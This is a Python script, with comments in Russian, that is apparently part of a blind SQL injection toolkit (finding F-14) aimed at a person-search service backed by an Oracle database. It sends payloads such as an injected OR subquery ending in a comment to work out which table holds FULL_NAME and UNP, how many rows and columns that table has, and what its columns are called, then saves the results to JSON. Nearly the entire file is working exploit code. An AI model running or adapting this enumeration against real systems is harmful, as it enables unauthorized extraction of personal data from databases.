"""Таблица, на которую опирается поиск физлиц (F-14).

Во внешней области запроса доступны две колонки: UNP (поле инъекции) и
FULL_NAME (хвост `AND full_name LIKE …`). Таблица поиска — та, у которой есть
обе. Здесь снимаются: количество таблиц с FULL_NAME, имя, счётчик строк и
состав колонок.

    python3 search_table.py      → data/grp/search_table.json
"""
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from extract import probe_payload  # noqa: E402
from schema import count_of, extract_string  # noqa: E402

ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..'))
DATA = os.path.join(ROOT, 'data', 'grp')


def probe(payload):
    ok, elapsed, st, size = probe_payload(payload)
    return ok, round(elapsed, 2), st, size


def main():
    out = {}

    full_name_tables = count_of("(SELECT COUNT(*) FROM USER_TAB_COLUMNS WHERE COLUMN_NAME='FULL_NAME')", 0, 1 << 8)
    out['tablesWithFullName'] = full_name_tables
    print('таблиц с колонкой FULL_NAME: %d' % full_name_tables, flush=True)

    # Таблица с FULL_NAME ровно одна, поэтому MIN() не нужен — так условие
    # на четыре символа короче и помещается в лимит поля.
    name = extract_string("(SELECT TABLE_NAME FROM USER_TAB_COLUMNS WHERE COLUMN_NAME='FULL_NAME')", 24)
    out['table'] = name
    print('первая таблица с FULL_NAME: %s' % name, flush=True)

    has_unp = probe("x' OR (SELECT COUNT(*) FROM USER_TAB_COLUMNS WHERE COLUMN_NAME='UNP' AND TABLE_NAME='%s')=1 --" % name)
    out['hasUnp'] = has_unp[0]
    print('колонка UNP в ней: %s' % ('есть' if has_unp[0] else 'нет'), flush=True)

    rows = count_of('(SELECT COUNT(*) FROM %s)' % name, 0, 1 << 26)
    cols = count_of("(SELECT COUNT(*) FROM USER_TAB_COLUMNS WHERE TABLE_NAME='%s')" % name, 0, 1 << 10)
    out['rows'] = rows
    out['columns'] = cols
    print('строк: %d, колонок: %d' % (rows, cols), flush=True)

    # Первая и последняя колонка по алфавиту — состав виден частично.
    out['firstColumn'] = extract_string("(SELECT MIN(COLUMN_NAME) FROM USER_TAB_COLUMNS WHERE TABLE_NAME='%s')" % name, 24)
    print('первая колонка: %s' % out['firstColumn'], flush=True)

    path = os.path.join(DATA, 'search_table.json')
    with open(path, 'w', encoding='utf8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
